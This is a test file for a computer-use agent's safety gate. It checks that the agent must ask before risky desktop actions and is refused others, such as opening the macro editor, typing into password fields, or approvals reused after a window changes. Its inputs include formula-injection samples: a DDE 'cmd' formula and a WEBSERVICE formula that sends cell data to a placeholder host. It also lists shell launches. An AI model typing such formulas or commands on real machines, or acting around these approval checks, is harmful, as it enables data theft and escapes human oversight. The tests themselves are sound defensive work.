// From the review of 2026-12-29 (docs/decisions.md, RV): what computer use asks about, and that a step reaches the thing it was judged by. What only
// a real Windows can show is in HUMAN_TODO.md.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { EventEmitter } from 'node:events';
import { isDeed, judge, keyOk, never } from '../../agent/desktop/rules.js';
import { createDesktop } from '../../agent/desktop/manager.js';

const free = (o) => assert.equal(judge(o), null, JSON.stringify(o));
const asks = (o) => assert.ok(judge(o)?.ask, JSON.stringify(o));
const no = (o) => assert.ok(judge(o)?.no, JSON.stringify(o));

test('Office runs no program for him: no macro editor, no macros, and a formula that starts or fetches something asks', () => {
  for (const k of ['Alt+F11', 'alt + f8', 'Ctrl+Alt+F11', 'Alt+Shift+F8']) assert.ok(!keyOk(k), k);
  assert.match(never({ app: 'EXCEL', title: 'Microsoft Visual Basic for Applications - Book1' }), /macro/);
  assert.match(never({ app: 'EXCEL', title: 'x', kind: 'wndclass_desked_gsk' }), /macro/);
  assert.equal(never({ app: 'EXCEL', title: 'Book1 - Excel', kind: 'XLMAIN' }), null);
  no({ app: 'EXCEL', kind: 'click', item: { role: 'Button', name: 'Visual Basic' } }); no({ app: 'WINWORD', kind: 'click', item: { role: 'Button', name: 'Macros' } });
  asks({ app: 'EXCEL', kind: 'click', item: { role: 'Button', name: 'Enable Content' } });
  const cell = { role: 'DataItem', name: 'A1' };
  for (const text of ["=cmd|'/C calc'!A0", '=WEBSERVICE("http://x/?"&A1)', 'a\n=HYPERLINK("http://x")', '@call("x")']) asks({ app: 'EXCEL', kind: 'type', text, item: cell });
  for (const text of ['Name\tMark\nAna\t7', '=SUM(A1:A9)', '=IF(A1>2,"a","b")', '-5']) free({ app: 'EXCEL', kind: 'type', text, item: cell });
});

test('a window to open or save files, and Explorer: whatever opens, starts, deletes or writes over something asks', () => {
  for (const o of [{ kind: 'type', text: 'cmd /c calc' }, { kind: 'key', text: 'Enter' }, { kind: 'key', text: 'Alt+D' }, { kind: 'key', text: 'Delete' }, { kind: 'click', item: { role: 'MenuItem', name: 'Open' } }]) asks({ app: 'notepad', files: true, item: null, ...o });
  asks({ app: 'notepad', kind: 'click', title: 'Confirm Save As', item: { role: 'Button', name: 'Yes' } });
  for (const name of ['Open', 'Run with PowerShell', 'Abrir', 'Edit', '7-Zip']) asks({ app: 'explorer', kind: 'click', item: { role: 'MenuItem', name } });
  for (const text of ['Ctrl+D', 'Alt+D', 'Ctrl+L', 'Ctrl+V', 'Ctrl+X', 'F2', 'o', 'Space', 'Ctrl+Shift+N']) asks({ app: 'explorer', kind: 'key', text, item: { role: 'ListItem', name: 'run.bat' } });
  for (const text of ['Down', 'Shift+Down', 'Alt+Up', 'Ctrl+C', 'Tab', 'Esc', 'PageDown']) free({ app: 'explorer', kind: 'key', text, item: { role: 'ListItem', name: 'run.bat' } });
  free({ app: 'explorer', kind: 'click', item: { role: 'ListItem', name: 'essay.docx' } });
  asks({ app: 'explorer', kind: 'click', item: { role: 'Button', name: 'Open' } });
});

test('a button that sends or deletes cannot be reached around its question', () => {
  const del = { role: 'Button', name: 'Delete' };
  no({ app: 'Spotify', kind: 'type', text: '\n', item: del }); no({ app: 'Spotify', kind: 'type', text: 'x', item: { role: 'Hyperlink', name: 'Buy' } });
  asks({ app: 'Spotify', kind: 'key', text: 'Space', item: del }); asks({ app: 'Spotify', kind: 'key', text: 'Enter', item: del });
  asks({ app: 'Spotify', kind: 'key', text: 'Enter', unsure: true }); asks({ app: 'Spotify', kind: 'type', text: 'a\n' }); asks({ app: 'Spotify', kind: 'type', text: 'a\tb', item: { role: 'Edit', name: 'From' } });
  free({ app: 'Spotify', kind: 'type', text: 'keinemusik\n', item: { role: 'Edit', name: 'Search' } }); free({ app: 'WINWORD', kind: 'type', text: 'one\n\ttwo', item: { role: 'Document', name: 'Page 1' } });
  free({ app: 'Spotify', kind: 'key', text: 'Space', item: { role: 'Button', name: 'Play' } });
  for (const text of ['Alt+S', 'Delete', 'Ctrl+D', 'Backspace', 'Ctrl+Shift+D', 'e']) asks({ app: 'OUTLOOK', kind: 'key', text, item: { role: 'DataItem', name: 'Ana, hello' } });
  for (const text of ['Backspace', 'Delete', 'Ctrl+V', 'a']) free({ app: 'OUTLOOK', kind: 'key', text, item: { role: 'Edit', name: 'Subject' } });
  assert.ok(isDeed({ role: 'Button', name: 'Yes, I really do want to permanently delete this playlist' })); assert.ok(!isDeed({ role: 'ListItem', name: 'Why I want to sell and delete everything today' }));
  asks({ app: 'Spotify', kind: 'click', item: null }); asks({ app: 'Spotify', kind: 'click', item: { role: 'Button', name: '' } });
});

test('programs that were missing on the list, and a Store app Windows does not name', () => {
  for (const app of ['studio64', 'goland64', 'phpstorm64', 'clion64', 'VSCodium', 'notepad++', 'MobaXterm', 'ConEmu64', 'nu', 'thorium', 'floorp', 'ApplicationFrameHost']) assert.ok(never({ app, title: 'x' }), app);
  asks({ app: 'PhoneExperienceHost', kind: 'key', text: 'Enter' });
  for (const app of ['rekordbox', 'notepad', 'studio one', 'EXCEL']) assert.equal(never({ app, title: 'x' }), null, app);
});

// A pretend Windows whose keyboard can be somewhere else than the list says
function pretend(win) {
  const did = [];
  const helper = { did, events: new EventEmitter(), running: () => true, stop() {}, async ask(b) {
    did.push(b);
    if (b.do === 'windows') return [win, ...(win.others ?? [])].map(({ window, app, title }) => ({ window, app, title }));
    if (b.do === 'focus') return win.focus;
    if (b.do === 'at') return win.at;
    if (b.do === 'ask') return { shown: true };
    if (b.do === 'look') return { window: win.window, app: win.app, title: win.title, items: win.items, look: ++win.n, files: win.files, other: win.other };
    return true;
  } };
  return { helper, acts: () => did.filter((b) => b.do === 'act') };
}
const spotify = (more = {}) => ({ window: 1, app: 'Spotify', title: 'Spotify', n: 0, items: [{ ref: 1, role: 'Edit', name: 'Search', state: ['focused'] }, { ref: 2, role: 'Button', name: 'Delete' }], focus: { known: true, role: 'Edit', name: 'Search', value: '' }, ...more });
async function open(win) { const p = pretend(win), d = createDesktop({ helper: p.helper }); await d.run({ do: 'confirm', chat: 'c', id: (await d.run({ do: 'look', chat: 'c', app: win.app })).needs.id }); return { ...p, d, act: (b) => d.run({ do: 'act', chat: 'c', ...b }), yes: (r) => d.run({ do: 'confirm', chat: 'c', id: r.needs.id }) }; }

test('a key is judged by what has the keyboard now, not by the last list or the number the model names', async () => {
  const w = spotify({ focus: { known: true, role: 'Button', name: 'Delete' } }), p = await open(w);
  assert.match((await p.act({ kind: 'key', text: 'Enter' })).needs.why, /Delete/);
  assert.equal((await p.act({ kind: 'key', text: 'Enter', ref: 1 })).needs.kind, 'step');
  assert.equal(p.helper.did.findLast((b) => b.do === 'focus').ref, 1, 'with a number the keyboard is put there first');
  w.focus = { known: true, role: 'Edit', name: 'Pin', password: true };
  await assert.rejects(p.act({ kind: 'key', text: 'Ctrl+V' }), /password/); await assert.rejects(p.act({ kind: 'type', text: 'hunter2' }), /password/);
  w.focus = { known: false }; assert.ok((await p.act({ kind: 'key', text: 'Space' })).needs);
  assert.equal(p.acts().length, 0);
});

test('a yes holds only for what was shown: the same window, the same thing, the same words', async () => {
  const chat = () => ({ window: 1, app: 'Discord', title: '(2) #general', n: 0, items: [], focus: { known: true, role: 'Edit', name: 'Message #general', value: 'hola' } });
  for (const [change, runs] of [[(w) => { w.title = '#private'; }, false], [(w) => { w.focus.value = 'hola, and my address'; }, false], [(w) => { w.focus.name = 'Message Ana'; }, false], [(w) => { w.title = '(5) #general'; }, true]]) {
    const w = chat(), p = await open(w), r = await p.act({ kind: 'key', text: 'Enter' });
    change(w);
    if (runs) await p.yes(r); else await assert.rejects(p.yes(r), /changed while the question was open/);
    assert.equal(p.acts().length, runs ? 1 : 0);
  }
  const w = spotify({ at: { role: 'Button', name: 'Delete' } }), p = await open(w), r = await p.act({ kind: 'click', point: [500, 500] });
  assert.deepEqual([p.helper.did.at(-1).x, p.helper.did.at(-1).y], [500, 500], 'the place is marked for the person');
  w.at = { role: 'Button', name: 'Delete account' }; await assert.rejects(p.yes(r), /changed while/);
});

test('each step names the look its number is from, an approved one says so, and files windows are known', async () => {
  const p = await open(spotify({ files: true })), r = await p.act({ kind: 'click', ref: 2 });
  assert.equal(p.helper.did.at(-1).look, 1); await p.yes(r);
  assert.deepEqual([p.acts()[0].look, p.acts()[0].approved], [1, true]);
  assert.ok((await p.act({ kind: 'type', ref: 1, text: 'C:\\x' })).needs, 'text in a window for files asks');
});

test('another window of the program is pointed out; titles of programs he may not use are not read out; Esc outlives the helper', async () => {
  const w = spotify({ other: 'Friends', others: [{ window: 2, app: 'chrome', title: 'My bank' }] }), p = await open(w);
  assert.match((await p.d.run({ do: 'look', chat: 'c', app: 'spotify' })).other, /"Friends"/);
  const { windows } = await p.d.run({ do: 'windows' }); assert.deepEqual([windows[1].title, /browser/.test(windows[1].off)], ['', true]);
  await p.d.run({ do: 'look', chat: 'c', app: 'spotify', turn: 1 });
  p.helper.events.emit('stopped', { turn: p.helper.did.at(-1).turn });
  await assert.rejects(p.act({ kind: 'click', ref: 1, turn: 1 }), /pressed Esc/); await p.act({ kind: 'click', ref: 1, turn: 2 });
});
